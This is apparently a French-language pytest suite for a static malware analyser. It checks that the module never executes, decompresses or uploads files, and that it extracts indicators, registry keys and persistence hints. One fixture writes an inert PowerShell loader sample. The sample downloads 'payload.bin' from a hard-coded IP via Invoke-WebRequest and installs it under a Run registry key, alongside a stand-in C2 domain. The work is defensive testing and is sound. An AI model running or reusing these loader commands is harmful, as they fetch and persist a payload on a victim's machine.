"""Analyse statique — contrainte absolue n.3 : SANS AUCUNE EXECUTION.

Deux familles de tests, et la premiere compte plus que la seconde :

  1. Ce que le module ne fait PAS. Il n'execute rien, il ne decompresse
     rien, il ne sort rien sur le reseau. Ces proprietes se verifient par
     absence — on inspecte le code source du module lui-meme, parce
     qu'une propriete negative ne se prouve pas en appelant la fonction
     une fois de plus.

  2. Ce qu'il extrait. IOC codes en dur, cles de registre, indices de
     persistance, entropie, imports sensibles — et le fait que ces
     indices soient presentes comme des HYPOTHESES, marquees priorite 3,
     jamais comme des preuves.
"""
from __future__ import annotations

import inspect
import re
import struct
from pathlib import Path

import pytest

import config
from tools import static_analyzer
from tools.file_analyzer import FileAnalysisError


# ---------------------------------------------------------------------
# Echantillons fabriques — jamais de vrai malware dans un depot
# ---------------------------------------------------------------------
@pytest.fixture
def script_charge(tmp_path: Path) -> Path:
    """Script portant les marqueurs qu'un chargeur porterait vraiment.

    Aucun code malveillant : uniquement les CHAINES qu'un analyste
    cherche. Le fichier est inerte, et de toute facon jamais execute.
    """
    contenu = "\n".join([
        "$ErrorActionPreference = 'SilentlyContinue'",
        "$serveur = 'http://185.220.101.45/payload.bin'",
        "$secours = 'malicious-c2.example.org'",
        "Invoke-WebRequest -Uri $serveur -OutFile $env:TEMP\\a.exe",
        "New-ItemProperty -Path "
        "'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' "
        "-Name Updater -Value $env:TEMP\\a.exe",
        "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce /v X",
        "URLDownloadToFile",
        "CreateRemoteThread",
        "IsDebuggerPresent",
        "# sha256 de reference : "
        "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
    ])
    chemin = tmp_path / "chargeur.ps1"
    chemin.write_text(contenu, encoding="utf-8")
    return chemin


@pytest.fixture
def fichier_anodin(tmp_path: Path) -> Path:
    chemin = tmp_path / "notes.txt"
    chemin.write_text("Compte rendu de reunion. Rien de notable.\n" * 20,
                      encoding="utf-8")
    return chemin


# ---------------------------------------------------------------------
# 1. Ce que le module ne fait pas
# ---------------------------------------------------------------------
_SOURCE = Path(static_analyzer.__file__).read_text(encoding="utf-8")


def test_aucun_appel_d_execution_dans_le_module():
    """Contrainte n.3 : la fonction d'execution n'existe pas.

    On ne teste pas « elle est desactivee » : on verifie qu'aucun moyen
    d'executer un fichier n'est seulement present dans le module.
    """
    interdits = [
        r"\bsubprocess\b", r"\bos\.system\b", r"\bos\.exec", r"\bos\.spawn",
        r"\bos\.popen\b", r"\beval\s*\(", r"\bexec\s*\(", r"\bcommands\b",
    ]
    for motif in interdits:
        assert not re.search(motif, _SOURCE), f"appel d'execution trouve : {motif}"


def test_aucune_decompression_automatique():
    """Une archive est hachee telle quelle : pas de bombe de decompression."""
    for motif in (r"\bzipfile\b", r"\btarfile\b", r"\brarfile\b",
                  r"\bpy7zr\b", r"\bgzip\.open\b", r"extractall"):
        assert not re.search(motif, _SOURCE), f"decompression trouvee : {motif}"


def test_aucun_televersement_depuis_ce_module():
    """REQ-S-01 : le contenu ne part jamais. Aucun envoi ici."""
    for motif in (r"\bfiles\s*=", r"\bupload", r"multipart", r"\brequests\.post\b"):
        assert not re.search(motif, _SOURCE, re.IGNORECASE), \
            f"envoi de contenu trouve : {motif}"


def test_rapport_declare_explicitement_l_absence_d_execution(script_charge):
    """Le rapport doit porter la garantie, pas seulement le code."""
    rapport = static_analyzer.analyze(str(script_charge)).to_dict()
    assert rapport["executed"] is False
    assert "jamais ete execute" in rapport["analysis_note"]


# ---------------------------------------------------------------------
# 2. Extraction
# ---------------------------------------------------------------------
def test_ioc_codes_en_dur_extraits(script_charge):
    rapport = static_analyzer.analyze(str(script_charge))
    iocs = rapport.extracted_iocs
    assert "185.220.101.45" in iocs.get("ips", [])
    assert any("malicious-c2.example.org" in d for d in iocs.get("domains", []))
    assert any("185.220.101.45" in u for u in iocs.get("urls", []))


def test_cles_de_registre_relevees(script_charge):
    rapport = static_analyzer.analyze(str(script_charge))
    jointes = " ".join(rapport.registry_keys).lower()
    assert "currentversion" in jointes


def test_persistance_signalee(script_charge):
    """Une cle Run n'est pas une cle comme une autre."""
    rapport = static_analyzer.analyze(str(script_charge))
    assert rapport.persistence_hints, "aucun indice de persistance releve"
    assert any("run" in h.lower() for h in rapport.persistence_hints)


def test_fichier_anodin_ne_declenche_rien(fichier_anodin):
    """Pas de faux positif sur un fichier ordinaire."""
    rapport = static_analyzer.analyze(str(fichier_anodin))
    assert not rapport.persistence_hints
    assert not rapport.registry_keys
    assert not rapport.extracted_iocs.get("ips")
    assert rapport.packed is False


def test_mitre_reste_une_hypothese(script_charge):
    """Les techniques deduites d'un import sont de priorite 3.

    Un programme legitime appelle VirtualAlloc. Presenter cela comme une
    preuve serait une faute d'analyse, pas seulement de code.
    """
    rapport = static_analyzer.analyze(str(script_charge)).to_dict()
    from tools import mitre
    techniques = rapport["mitre_hypotheses"]
    if techniques:
        enrichies = mitre.enrich([{"id": t, "sources": ["static_analysis"]}
                                  for t in techniques])
        assert all(e["priority"] == 3 for e in enrichies)
        assert all("hypothese" in e["basis"] for e in enrichies)


def test_resume_comportemental_ne_conclut_pas(script_charge):
    """Le resume doit rester prudent : indices, pas verdict."""
    rapport = static_analyzer.analyze(str(script_charge))
    texte = static_analyzer.behavioural_summary(rapport).lower()
    assert texte
    assert "hypoth" in texte or "indice" in texte or "statique" in texte


# ---------------------------------------------------------------------
# Entropie
# ---------------------------------------------------------------------
def test_entropie_texte_repetitif_est_basse():
    assert static_analyzer._entropy(b"A" * 4096) == pytest.approx(0.0)


def test_entropie_donnees_variees_est_haute():
    """256 octets distincts : entropie maximale, 8 bits par octet."""
    assert static_analyzer._entropy(bytes(range(256)) * 16) == pytest.approx(8.0)


def test_entropie_vide_ne_leve_pas():
    assert static_analyzer._entropy(b"") == 0.0


# ---------------------------------------------------------------------
# Entrees malformees : rejet propre, jamais d'exception nue
# ---------------------------------------------------------------------
def test_fichier_absent_rejete_proprement(tmp_path):
    with pytest.raises(FileAnalysisError):
        static_analyzer.analyze(str(tmp_path / "jamais_cree.exe"))


def test_repertoire_rejete_proprement(tmp_path):
    with pytest.raises(FileAnalysisError):
        static_analyzer.analyze(str(tmp_path))


def test_chemin_vide_rejete_proprement():
    with pytest.raises(FileAnalysisError):
        static_analyzer.analyze("")


def test_fichier_vide_rejete_avec_un_motif_lisible(tmp_path):
    """Zero octet : refus explicite, jamais un rapport vide silencieux.

    Le hash d'un fichier vide est constant et ne renseigne sur rien.
    Produire une fiche d'analyse le laisserait croire le contraire.
    """
    chemin = tmp_path / "vide.bin"
    chemin.write_bytes(b"")
    with pytest.raises(FileAnalysisError, match="vide"):
        static_analyzer.analyze(str(chemin))


def test_gros_fichier_jamais_refuse_mais_couverture_annoncee(tmp_path, monkeypatch):
    """Au-dela de la fenetre : on disseque ce qu'on peut, et on le DIT.

    Un refus fonde sur la taille ne protegeait de rien — la fenetre de
    lecture est la seule borne memoire du module. Ce qui compte, c'est
    que le rapport ne laisse jamais croire qu'il porte sur tout le
    fichier.

    La fenetre est reduite pour le test : ecrire 64 Mo sur disque a
    chaque execution de la suite serait un cout inutile.
    """
    monkeypatch.setattr(config, "DEEP_SCAN_WINDOW_BYTES", 4096)
    monkeypatch.setattr(static_analyzer, "_MAX_SCAN_BYTES", 4096)
    chemin = tmp_path / "gros.bin"
    chemin.write_bytes(b"MZ" + bytes(20000))

    rapport = static_analyzer.analyze(str(chemin))          # ne leve pas
    assert rapport.sha256, "l'empreinte porte sur la totalite du fichier"

    d = rapport.to_dict()
    assert d["scanned_bytes"] == 4096
    assert d["total_bytes"] == 20002
    assert d["coverage_percent"] < 100
    assert any("%" in w for w in rapport.warnings),         "la couverture partielle doit etre annoncee, jamais silencieuse"


def test_petit_fichier_couverture_totale(tmp_path):
    """Sous la fenetre : couverture complete, aucun avertissement de taille."""
    chemin = tmp_path / "petit.bin"
    chemin.write_bytes(b"MZ" + bytes(500))
    d = static_analyzer.analyze(str(chemin)).to_dict()
    assert d["coverage_percent"] == 100.0
    assert not any("%" in w for w in d["warnings"])


# ---------------------------------------------------------------------
# PE — seulement si pefile est installe
# ---------------------------------------------------------------------
def _pe_minimal() -> bytes:
    """PE 32 bits minimal et inerte : en-tetes seuls, aucun code.

    Il sert uniquement a verifier que le chemin PE du module est emprunte
    et qu'il ne leve pas. Aucune instruction executable n'y figure.
    """
    en_tete_dos = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x80) + b"\x00" * 60
    en_tete_dos = en_tete_dos[:0x80].ljust(0x80, b"\x00")
    en_tete_dos = bytearray(en_tete_dos)
    en_tete_dos[0x3C:0x40] = struct.pack("<I", 0x80)

    fichier = struct.pack("<HHIIIHH", 0x014C, 1, 0, 0, 0, 0xE0, 0x0102)
    optionnel = struct.pack("<HBBIIIIII", 0x010B, 1, 0, 0x200, 0, 0,
                            0x1000, 0x1000, 0x2000)
    optionnel += struct.pack("<I", 0x400000)
    optionnel += struct.pack("<II", 0x1000, 0x200)
    optionnel += struct.pack("<HHHHHH", 4, 0, 0, 0, 4, 0)
    optionnel += struct.pack("<IIIIHH", 0, 0x2000, 0x200, 0, 2, 0)
    optionnel += struct.pack("<IIIII", 0x100000, 0x1000, 0x100000, 0x1000, 0)
    optionnel += struct.pack("<I", 16) + b"\x00" * (16 * 8)
    optionnel = optionnel.ljust(0xE0, b"\x00")

    section = (b".text\x00\x00\x00" + struct.pack(
        "<IIIIIIHHI", 0x100, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020))

    return bytes(en_tete_dos) + b"PE\x00\x00" + fichier + optionnel + section


@pytest.mark.skipif(
    __import__("importlib").util.find_spec("pefile") is None,
    reason="pefile absent")
def test_chemin_pe_ne_leve_pas(tmp_path):
    """Un PE malforme doit produire un avertissement, pas une exception."""
    chemin = tmp_path / "minimal.exe"
    chemin.write_bytes(_pe_minimal())
    rapport = static_analyzer.analyze(str(chemin))
    assert rapport.sha256
    assert rapport.to_dict()["executed"] is False
